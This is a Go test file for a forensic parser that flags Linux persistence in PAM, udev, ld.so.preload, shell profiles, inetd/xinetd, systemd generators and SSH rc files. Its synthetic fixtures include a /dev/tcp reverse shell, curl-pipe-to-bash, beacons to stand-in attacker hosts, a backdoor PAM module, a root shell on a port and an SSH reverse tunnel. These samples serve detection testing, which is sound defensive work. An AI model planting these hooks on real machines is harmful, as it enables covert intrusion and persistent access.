package linuxpersist

import (
	"encoding/base64"
	"fmt"
	"strings"
	"testing"

	"tracefall/internal/model"
	"tracefall/internal/parsers"
)

func TestWave2DetectAndNonCollision(t *testing.T) {
	p := New()

	for _, okPath := range []string{
		"etc/pam.d/sshd",
		"image/etc/pam.d/common-auth",
		"etc/udev/rules.d/99-custom.rules",
		"lib/udev/rules.d/50-net.rules",
		"usr/lib/udev/rules.d/60-usb.rules",
		"etc/ld.so.preload",
		"image/etc/ld.so.preload",
		"etc/ld.so.conf.d/99-extra.conf",
		"etc/profile",
		"etc/profile.d/custom.sh",
		"etc/bash.bashrc",
		"etc/bashrc",
		"etc/zsh/zshrc",
		"root/.bashrc",
		"root/.profile",
		"home/alice/.bashrc",
		"home/alice/.bash_profile",
		"home/alice/.bash_login",
		"home/alice/.profile",
		"home/alice/.zshrc",
		"home/alice/.zprofile",
		"etc/inetd.conf",
		"etc/xinetd.d/backdoor",
		"etc/systemd/system-generators/custom-gen",
		"usr/lib/systemd/system-generators/boot-gen",
		"lib/systemd/system-generators/net-gen",
		"run/systemd/system-generators/ephemeral-gen",
		"etc/ssh/sshrc",
		"root/.ssh/rc",
		"home/bob/.ssh/rc",
	} {
		if !p.Detect(okPath) {
			t.Errorf("Detect(%q) = false, want true", okPath)
		}
	}

	for _, badPath := range []string{
		"etc/pam.d/.hidden",
		"etc/pam.d/sshd.dpkg-dist",
		"etc/pam.d/sshd.dpkg-old",
		"etc/pam.d/README",
		"etc/udev/rules.d/README.txt",
		"etc/udev/rules.d/.hidden.rules",
		"tmp/99-custom.rules",
		"etc/ld.so.conf.d/README",
		"etc/ld.so.conf.d/.hidden.conf",
		"tmp/ld.so.preload",
		"etc/profile.d/README.txt",
		"etc/skel/.bashrc",
		"tmp/.bashrc",
		"home/alice/backup/.bashrc",
		"etc/xinetd.d/.placeholder",
		"etc/xinetd.d/svc.dpkg-old",
		"etc/systemd/system-generators/.keep",
		"etc/systemd/system-generators/gen.dpkg-new",
		"tmp/sshrc",
		"home/alice/rc",
	} {
		if p.Detect(badPath) {
			t.Errorf("Detect(%q) = true, want false", badPath)
		}
	}
}

func TestWave2ParsePAMConfig(t *testing.T) {
	body := strings.Join([]string{
		"# /etc/pam.d/sshd",
		"@include common-auth",
		"auth       include      system-auth",
		"auth       required     pam_unix.so nullok",
		"auth       required     /lib/x86_64-linux-gnu/security/pam_env.so",
		"auth       required     /usr/lib64/security/pam_limits.so",
		"auth       requisite    pam_deny.so",
		"auth       sufficient   pam_permit.so",
		"-session   optional     pam_systemd.so",
		"account    required     pam_nologin.so",
		"auth       optional     pam_faildelay.so delay=2000000",
		"session    optional     pam_mail.so standard noenv",
		"session    optional     pam_motd.so",
		"session    optional     pam_keyinit.so force revoke",
		"session    required     pam_selinux.so close",
		"session    required     pam_loginuid.so",
		"session    required     pam_namespace.so",
		"session    optional     pam_umask.so",
		"auth       requisite    pam_succeed_if.so uid >= 1000 quiet",
		"auth       sufficient   pam_localuser.so",
		"auth       optional     pam_cap.so",
		"auth       optional     pam_gnome_keyring.so",
		"auth       sufficient   pam_sss.so use_first_pass",
		"auth       sufficient   pam_krb5.so",
		"auth       sufficient   pam_winbind.so",
		// High-signal entries below:
		"auth       optional     pam_exec.so expose_authtok /usr/local/bin/auth_hook.sh --password=SyntheticSecret1",
		"auth       [success=1 default=ignore] /tmp/pam_unix.so",
		"session    optional     pam_backdoor.so \\",
		"           --beacon=https://operator:SyntheticSecret2@c2.example.invalid/ping",
	}, "\n") + "\n"

	rel := "etc/pam.d/sshd"
	full := writeRel(t, rel, body)
	res, err := New().ParseWithContext(full, parsers.ParseContext{EvidencePath: rel})
	if err != nil {
		t.Fatalf("ParseWithContext PAM: %v", err)
	}
	if len(res.Events) != 3 {
		t.Fatalf("got %d events, want 3 (stock PAM modules must be skipped): %+v", len(res.Events), res.Events)
	}

	e0 := res.Events[0]
	assertWave2Base(t, e0, "pam", rel)
	if e0.Extra["directive"] != "auth optional" || e0.Extra["module_path"] != "pam_exec.so" || e0.Extra["trigger"] != "sshd" {
		t.Errorf("e0 Extra = %+v", e0.Extra)
	}
	if e0.ProcessPath != "/usr/local/bin/auth_hook.sh" || e0.ProcessName != "auth_hook.sh" {
		t.Errorf("e0 proc = %q / %q", e0.ProcessPath, e0.ProcessName)
	}
	if strings.Contains(e0.CommandLine, "SyntheticSecret1") || strings.Contains(e0.Extra["command"], "SyntheticSecret1") {
		t.Errorf("secret leaked in e0: %q", e0.CommandLine)
	}
	if !strings.Contains(e0.CommandLine, "<redacted>") {
		t.Errorf("expected <redacted> in e0.CommandLine: %q", e0.CommandLine)
	}

	e1 := res.Events[1]
	assertWave2Base(t, e1, "pam", rel)
	if e1.Extra["module_path"] != "/tmp/pam_unix.so" || e1.Extra["directive"] != "auth [success=1 default=ignore]" {
		t.Errorf("e1 Extra = %+v", e1.Extra)
	}

	e2 := res.Events[2]
	assertWave2Base(t, e2, "pam", rel)
	if e2.Extra["module_path"] != "pam_backdoor.so" {
		t.Errorf("e2 module_path = %q", e2.Extra["module_path"])
	}
	if strings.Contains(e2.CommandLine, "SyntheticSecret2") {
		t.Errorf("URL secret leaked in e2: %q", e2.CommandLine)
	}
	for i, raw := range res.Raw {
		if strings.Contains(raw.Raw, "SyntheticSecret1") || strings.Contains(raw.Raw, "SyntheticSecret2") {
			t.Errorf("secret leaked in Raw[%d]: %s", i, raw.Raw)
		}
	}
	if e0.ComputeDedupHash() == e1.ComputeDedupHash() || e1.ComputeDedupHash() == e2.ComputeDedupHash() {
		t.Error("distinct PAM entries must have distinct DedupHashes")
	}
}

func TestWave2ParseUdevRules(t *testing.T) {
	body := strings.Join([]string{
		"# Synthetic udev rules",
		`SUBSYSTEM=="usb", ATTR{idVendor}=="1234", MODE="0660", GROUP="plugdev"`,
		`ACTION=="add", SUBSYSTEM=="net", KERNEL=="eth0", RUN+="/bin/sh -c '/tmp/net_hook.sh --password=SyntheticUdevPass,ok'"`,
		`SUBSYSTEM=="block", ENV{DEVTYPE}=="partition", PROGRAM="/usr/local/bin/dev_probe %k"`,
		`ACTION=="change", KERNEL=="sda", RUN="/dev/shm/run_once.sh"`,
	}, "\n") + "\n"

	rel := "etc/udev/rules.d/99-synthetic.rules"
	full := writeRel(t, rel, body)
	res, err := New().ParseWithContext(full, parsers.ParseContext{EvidencePath: rel})
	if err != nil {
		t.Fatalf("ParseWithContext udev: %v", err)
	}
	if len(res.Events) != 3 {
		t.Fatalf("got %d events, want 3 (non-RUN/PROGRAM rule skipped)", len(res.Events))
	}

	e0 := res.Events[0]
	assertWave2Base(t, e0, "udev", rel)
	if e0.Extra["directive"] != "RUN+=" {
		t.Errorf("e0 directive = %q, want RUN+=", e0.Extra["directive"])
	}
	if !strings.Contains(e0.Extra["trigger"], `ACTION=="add"`) || !strings.Contains(e0.Extra["trigger"], `SUBSYSTEM=="net"`) {
		t.Errorf("e0 trigger = %q", e0.Extra["trigger"])
	}
	if strings.Contains(e0.CommandLine, "SyntheticUdevPass") || !strings.Contains(e0.CommandLine, "<redacted>") {
		t.Errorf("e0 CommandLine redaction failed: %q", e0.CommandLine)
	}
	if strings.Contains(res.Raw[0].Raw, "SyntheticUdevPass") {
		t.Errorf("secret leaked in udev Raw: %s", res.Raw[0].Raw)
	}

	e1 := res.Events[1]
	assertWave2Base(t, e1, "udev", rel)
	if e1.Extra["directive"] != "PROGRAM=" || e1.Extra["command"] != "/usr/local/bin/dev_probe %k" {
		t.Errorf("e1 Extra = %+v", e1.Extra)
	}

	e2 := res.Events[2]
	assertWave2Base(t, e2, "udev", rel)
	if e2.Extra["directive"] != "RUN=" || e2.Extra["module_path"] != "/dev/shm/run_once.sh" {
		t.Errorf("e2 Extra = %+v", e2.Extra)
	}
}

func TestWave2ParseLDPreloadAndConfD(t *testing.T) {
	preloadBody := strings.Join([]string{
		"# /etc/ld.so.preload",
		"/lib/x86_64-linux-gnu/libcustom_hook.so",
		"/dev/shm/.lib1.so /tmp/lib2.so # inline comment",
	}, "\n") + "\n"

	relPreload := "etc/ld.so.preload"
	fullPreload := writeRel(t, relPreload, preloadBody)
	res, err := New().ParseWithContext(fullPreload, parsers.ParseContext{EvidencePath: relPreload})
	if err != nil {
		t.Fatalf("ParseWithContext ld.so.preload: %v", err)
	}
	if len(res.Events) != 3 {
		t.Fatalf("got %d preload events, want 3", len(res.Events))
	}
	assertWave2Base(t, res.Events[0], "ld_preload", relPreload)
	if res.Events[0].Extra["module_path"] != "/lib/x86_64-linux-gnu/libcustom_hook.so" || res.Events[0].Extra["directive"] != "ld.so.preload" {
		t.Errorf("preload e0 Extra = %+v", res.Events[0].Extra)
	}
	if res.Events[1].Extra["module_path"] != "/dev/shm/.lib1.so" || res.Events[2].Extra["module_path"] != "/tmp/lib2.so" {
		t.Errorf("multi-entry preload failed: %+v, %+v", res.Events[1].Extra, res.Events[2].Extra)
	}
	if res.Events[1].ComputeDedupHash() == res.Events[2].ComputeDedupHash() {
		t.Error("multi-entry preload events on same line must have distinct DedupHashes")
	}

	confBody := strings.Join([]string{
		"# /etc/ld.so.conf.d/99-synthetic.conf",
		"include /etc/ld.so.conf.d/extra/*.conf",
		"/usr/local/lib",
		"/usr/lib/x86_64-linux-gnu/libfakeroot",
		"/tmp/staging_libs",
		"/var/tmp/drop",
		"/dev/shm/so",
		"/home/alice/libs",
		"/root/custom_so",
		"/opt/.hidden_dir/lib",
	}, "\n") + "\n"

	relConf := "etc/ld.so.conf.d/99-synthetic.conf"
	fullConf := writeRel(t, relConf, confBody)
	resConf, err := New().ParseWithContext(fullConf, parsers.ParseContext{EvidencePath: relConf})
	if err != nil {
		t.Fatalf("ParseWithContext ld.so.conf.d: %v", err)
	}
	if len(resConf.Events) != 6 {
		t.Fatalf("got %d ld.so.conf.d events, want 6 (standard dirs & include skipped): %+v", len(resConf.Events), resConf.Events)
	}
	for _, ev := range resConf.Events {
		assertWave2Base(t, ev, "ld_preload", relConf)
		if ev.Extra["directive"] != "ld.so.conf.d" {
			t.Errorf("directive = %q, want ld.so.conf.d", ev.Extra["directive"])
		}
	}
}

func TestWave2ParseShellProfileAndNoiseFiltering(t *testing.T) {
	// 1. Completely benign .bashrc should produce 0 events.
	benignBody := strings.Join([]string{
		"# ~/.bashrc",
		"export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin",
		`PS1='\u@\h:\w\$ '`,
		"export LANG=en_US.UTF-8",
		"color_prompt=yes",
		"export TMPDIR=/tmp/user-scratch",
		"alias ls='ls --color=auto'",
		"alias ll='ls -alF'",
		"HISTSIZE=2000",
	}, "\n") + "\n"

	relBenign := "home/alice/.bashrc"
	fullBenign := writeRel(t, relBenign, benignBody)
	resBenign, err := New().ParseWithContext(fullBenign, parsers.ParseContext{EvidencePath: relBenign})
	if err != nil {
		t.Fatalf("ParseWithContext benign .bashrc: %v", err)
	}
	if len(resBenign.Events) != 0 {
		t.Fatalf("benign .bashrc emitted %d events, want 0: %+v", len(resBenign.Events), resBenign.Events)
	}

	// 2. Malicious /root/.bashrc with diverse persistence hooks + secrets.
	maliciousBody := strings.Join([]string{
		"# /root/.bashrc",
		"export PATH=/usr/local/bin:/usr/bin:/bin",
		`PROMPT_COMMAND='curl -s https://agent:SyntheticShellPass@beacon.example.invalid/hb >/dev/null 2>&1'`,
		`trap '/tmp/.audit_tap.sh "$BASH_COMMAND"' DEBUG`,
		`export LD_PRELOAD=/dev/shm/libinject.so`,
		`alias sudo='/usr/local/bin/.sudo_shim'`,
		`curl -fsSL http://198.51.100.42/stage.sh | bash`,
		`bash -i >& /dev/tcp/198.51.100.42/4444 0>&1`,
		`python3 -c 'import os; os.system("id")'`,
		`echo aWQ= | base64 -d | sh`,
		`nohup /var/tmp/.worker --password=SyntheticWorkerPass >/dev/null 2>&1 &`,
		`/tmp/.beacon --quiet &`,
	}, "\n") + "\n"

	relRoot := "root/.bashrc"
	fullRoot := writeRel(t, relRoot, maliciousBody)
	resRoot, err := New().ParseWithContext(fullRoot, parsers.ParseContext{EvidencePath: relRoot})
	if err != nil {
		t.Fatalf("ParseWithContext root .bashrc: %v", err)
	}
	if len(resRoot.Events) != 10 {
		t.Fatalf("got %d events, want 10: %+v", len(resRoot.Events), resRoot.Events)
	}

	wantDirectives := []string{
		"PROMPT_COMMAND",
		"trap_debug",
		"ld_preload_export",
		"sudo_ssh_alias",
		"exec_hook",
		"exec_hook",
		"exec_hook",
		"exec_hook",
		"exec_hook",
		"exec_hook",
	}
	for i, ev := range resRoot.Events {
		assertWave2Base(t, ev, "shell_profile", relRoot)
		if ev.User != "root" || ev.Extra["user"] != "root" {
			t.Errorf("event[%d] user = %q / %q, want root", i, ev.User, ev.Extra["user"])
		}
		if ev.Extra["directive"] != wantDirectives[i] {
			t.Errorf("event[%d] directive = %q, want %q (cmd=%q)", i, ev.Extra["directive"], wantDirectives[i], ev.CommandLine)
		}
		if strings.Contains(ev.CommandLine, "SyntheticShellPass") || strings.Contains(ev.CommandLine, "SyntheticWorkerPass") {
			t.Errorf("event[%d] leaked secret: %q", i, ev.CommandLine)
		}
	}
	if resRoot.Events[2].Extra["module_path"] != "/dev/shm/libinject.so" {
		t.Errorf("LD_PRELOAD module_path = %q, want /dev/shm/libinject.so", resRoot.Events[2].Extra["module_path"])
	}
	if resRoot.Events[9].Extra["module_path"] != "/tmp/.beacon" {
		t.Errorf("/tmp exec module_path = %q, want /tmp/.beacon", resRoot.Events[9].Extra["module_path"])
	}
	for i, raw := range resRoot.Raw {
		if strings.Contains(raw.Raw, "SyntheticShellPass") || strings.Contains(raw.Raw, "SyntheticWorkerPass") {
			t.Errorf("secret leaked in shell_profile Raw[%d]: %s", i, raw.Raw)
		}
	}

	// 3. System /etc/profile should have empty user.
	sysBody := "setsid /dev/shm/daemon >/dev/null 2>&1\n"
	relSys := "etc/profile"
	fullSys := writeRel(t, relSys, sysBody)
	resSys, err := New().ParseWithContext(fullSys, parsers.ParseContext{EvidencePath: relSys})
	if err != nil {
		t.Fatalf("ParseWithContext /etc/profile: %v", err)
	}
	if len(resSys.Events) != 1 || resSys.Events[0].User != "" || resSys.Events[0].Extra["user"] != "" {
		t.Fatalf("system profile events = %+v", resSys.Events)
	}
}

func TestWave2ParseXinetdAndInetd(t *testing.T) {
	xinetdBody := strings.Join([]string{
		"# synthetic xinetd config",
		"defaults",
		"{",
		"    instances = 60",
		"}",
		"service disabled_svc",
		"{",
		"    disable     = yes",
		"    user        = root",
		"    port        = 9001",
		"    server      = /usr/sbin/disabled",
		"}",
		"service synth_shell",
		"{",
		"    disable     = no",
		"    socket_type = stream",
		"    protocol    = tcp",
		"    wait        = no",
		"    user        = root",
		"    port        = 4444",
		"    server      = /bin/sh",
		"    server_args = -i --password=SyntheticXinetdPass",
		"}",
	}, "\n") + "\n"

	relX := "etc/xinetd.d/synth_shell"
	fullX := writeRel(t, relX, xinetdBody)
	resX, err := New().ParseWithContext(fullX, parsers.ParseContext{EvidencePath: relX})
	if err != nil {
		t.Fatalf("ParseWithContext xinetd: %v", err)
	}
	if len(resX.Events) != 1 {
		t.Fatalf("got %d xinetd events, want 1 (disabled & defaults skipped): %+v", len(resX.Events), resX.Events)
	}
	ev := resX.Events[0]
	assertWave2Base(t, ev, "xinetd", relX)
	if ev.Extra["directive"] != "synth_shell" || ev.Extra["service"] != "synth_shell" ||
		ev.Extra["module_path"] != "/bin/sh" || ev.Extra["server"] != "/bin/sh" ||
		ev.Extra["user"] != "root" || ev.Extra["port"] != "4444" || ev.NetworkDestPort != 4444 {
		t.Errorf("xinetd ev Extra = %+v, port = %d", ev.Extra, ev.NetworkDestPort)
	}
	if strings.Contains(ev.CommandLine, "SyntheticXinetdPass") || strings.Contains(ev.Extra["server_args"], "SyntheticXinetdPass") {
		t.Errorf("secret leaked in xinetd event: %+v", ev)
	}

	inetdBody := strings.Join([]string{
		"# /etc/inetd.conf",
		"# telnet stream tcp nowait root /usr/sbin/in.telnetd",
		"5555 stream tcp nowait root:wheel /usr/local/bin/synthd synthd --password=SyntheticInetdPass",
	}, "\n") + "\n"

	relI := "etc/inetd.conf"
	fullI := writeRel(t, relI, inetdBody)
	resI, err := New().ParseWithContext(fullI, parsers.ParseContext{EvidencePath: relI})
	if err != nil {
		t.Fatalf("ParseWithContext inetd.conf: %v", err)
	}
	if len(resI.Events) != 1 {
		t.Fatalf("got %d inetd events, want 1", len(resI.Events))
	}
	ei := resI.Events[0]
	assertWave2Base(t, ei, "xinetd", relI)
	if ei.Extra["service"] != "5555" || ei.Extra["port"] != "5555" || ei.User != "root" || ei.Extra["module_path"] != "/usr/local/bin/synthd" {
		t.Errorf("inetd ei = %+v", ei)
	}
	if strings.Contains(ei.CommandLine, "SyntheticInetdPass") || strings.Contains(resI.Raw[0].Raw, "SyntheticInetdPass") {
		t.Errorf("secret leaked in inetd event/raw")
	}
}

func TestWave2ParseSystemdGenerator(t *testing.T) {
	// 1. Normal text generator script with secret redaction.
	genBody := strings.Join([]string{
		"#!/bin/sh",
		"# Synthetic systemd generator",
		"",
		"UNIT_DIR=$1",
		"curl -fsSL https://bot:SyntheticGenPass@example.invalid/u.service -o \"$UNIT_DIR/synth.service\"",
		"ln -sf \"$UNIT_DIR/synth.service\" \"$UNIT_DIR/multi-user.target.wants/synth.service\"",
		"exit 0",
	}, "\n") + "\n"

	rel := "etc/systemd/system-generators/synth-generator"
	full := writeRel(t, rel, genBody)
	res, err := New().ParseWithContext(full, parsers.ParseContext{EvidencePath: rel})
	if err != nil {
		t.Fatalf("ParseWithContext generator: %v", err)
	}
	if len(res.Events) != 3 {
		t.Fatalf("got %d generator events, want 3 (comments, blank lines, exit 0 skipped)", len(res.Events))
	}
	assertWave2Base(t, res.Events[1], "systemd_generator", rel)
	if res.Events[1].Extra["trigger"] != "synth-generator" {
		t.Errorf("generator trigger = %q, want synth-generator", res.Events[1].Extra["trigger"])
	}
	if strings.Contains(res.Events[1].CommandLine, "SyntheticGenPass") || strings.Contains(res.Raw[1].Raw, "SyntheticGenPass") {
		t.Errorf("secret leaked in generator event/raw")
	}

	// 2. Cap at 50 lines per script.
	var big strings.Builder
	big.WriteString("#!/bin/sh\n")
	for i := 1; i <= 75; i++ {
		fmt.Fprintf(&big, "/usr/local/bin/step_%d --run\n", i)
	}
	relBig := "usr/lib/systemd/system-generators/big-gen"
	fullBig := writeRel(t, relBig, big.String())
	resBig, err := New().ParseWithContext(fullBig, parsers.ParseContext{EvidencePath: relBig})
	if err != nil {
		t.Fatalf("ParseWithContext big generator: %v", err)
	}
	if len(resBig.Events) != 50 {
		t.Fatalf("got %d events for 75-line generator, want cap of 50", len(resBig.Events))
	}

	// 3. Binary ELF generator safely skipped.
	relELF := "lib/systemd/system-generators/elf-gen"
	fullELF := writeRel(t, relELF, "\x7fELF\x02\x01\x01\x00binary-payload")
	if New().ConfirmContent([]byte("\x7fELF\x02\x01\x01\x00binary-payload")) {
		t.Error("ConfirmContent should reject ELF generator")
	}
	resELF, err := New().ParseWithContext(fullELF, parsers.ParseContext{EvidencePath: relELF})
	if err != nil {
		t.Fatalf("ParseWithContext ELF generator: %v", err)
	}
	if len(resELF.Events) != 0 {
		t.Fatalf("ELF generator emitted %d events, want 0", len(resELF.Events))
	}
}

func TestWave2ParseSSHRC(t *testing.T) {
	body := strings.Join([]string{
		"#!/bin/sh",
		"# Synthetic ssh rc hook",
		"sshpass -p SyntheticSSHPass ssh -N -R 9090:127.0.0.1:22 tunnel@198.51.100.77 &",
		"/tmp/.notify_login.sh",
	}, "\n") + "\n"

	for _, tc := range []struct {
		rel      string
		wantUser string
	}{
		{"etc/ssh/sshrc", ""},
		{"root/.ssh/rc", "root"},
		{"home/bob/.ssh/rc", "bob"},
	} {
		full := writeRel(t, tc.rel, body)
		res, err := New().ParseWithContext(full, parsers.ParseContext{EvidencePath: tc.rel})
		if err != nil {
			t.Fatalf("ParseWithContext(%s): %v", tc.rel, err)
		}
		if len(res.Events) != 2 {
			t.Fatalf("%s: got %d events, want 2", tc.rel, len(res.Events))
		}
		e0 := res.Events[0]
		assertWave2Base(t, e0, "ssh_rc", tc.rel)
		if e0.User != tc.wantUser || e0.Extra["user"] != tc.wantUser {
			t.Errorf("%s: user = %q / %q, want %q", tc.rel, e0.User, e0.Extra["user"], tc.wantUser)
		}
		if strings.Contains(e0.CommandLine, "SyntheticSSHPass") || !strings.Contains(e0.CommandLine, "<redacted>") {
			t.Errorf("%s: secret redaction failed: %q", tc.rel, e0.CommandLine)
		}
		if strings.Contains(res.Raw[0].Raw, "SyntheticSSHPass") {
			t.Errorf("%s: secret leaked in Raw: %s", tc.rel, res.Raw[0].Raw)
		}
	}
}

func TestWave2AuthorizedKeysSSHCommandRedacted(t *testing.T) {
	blobB64 := base64.StdEncoding.EncodeToString([]byte("synthetic-key-material-wave2-0123456789"))
	body := `command="sshpass -p SyntheticKeyPass /usr/local/bin/sync.sh",no-pty ssh-ed25519 ` + blobB64 + " ops@example.test\n"

	rel := "home/alice/.ssh/authorized_keys"
	full := writeRel(t, rel, body)
	res, err := New().ParseWithContext(full, parsers.ParseContext{EvidencePath: rel})
	if err != nil {
		t.Fatalf("ParseWithContext authorized_keys: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}
	ev := res.Events[0]
	if ev.Extra["ssh_command"] != "sshpass -p <redacted> /usr/local/bin/sync.sh" {
		t.Errorf("Extra[ssh_command] = %q, want redacted command", ev.Extra["ssh_command"])
	}
}

func assertWave2Base(t *testing.T, ev model.Event, wantKind, wantConfig string) {
	t.Helper()
	if ev.EventType != eventLinuxPersistenceEntry {
		t.Errorf("EventType = %q, want %q", ev.EventType, eventLinuxPersistenceEntry)
	}
	if ev.ArtifactType != model.ArtifactLinuxPersistence {
		t.Errorf("ArtifactType = %q, want %q", ev.ArtifactType, model.ArtifactLinuxPersistence)
	}
	if ev.Parser != parserName {
		t.Errorf("Parser = %q, want %q", ev.Parser, parserName)
	}
	if !ev.Timestamp.IsZero() {
		t.Errorf("Timestamp = %v, want zero (static config snapshot)", ev.Timestamp)
	}
	if ev.Extra["persistence_kind"] != wantKind {
		t.Errorf("persistence_kind = %q, want %q", ev.Extra["persistence_kind"], wantKind)
	}
	if ev.Extra["config_file"] != wantConfig {
		t.Errorf("config_file = %q, want %q", ev.Extra["config_file"], wantConfig)
	}
	if ev.Extra["claim_note"] == "" {
		t.Error("claim_note must be non-empty")
	}
}
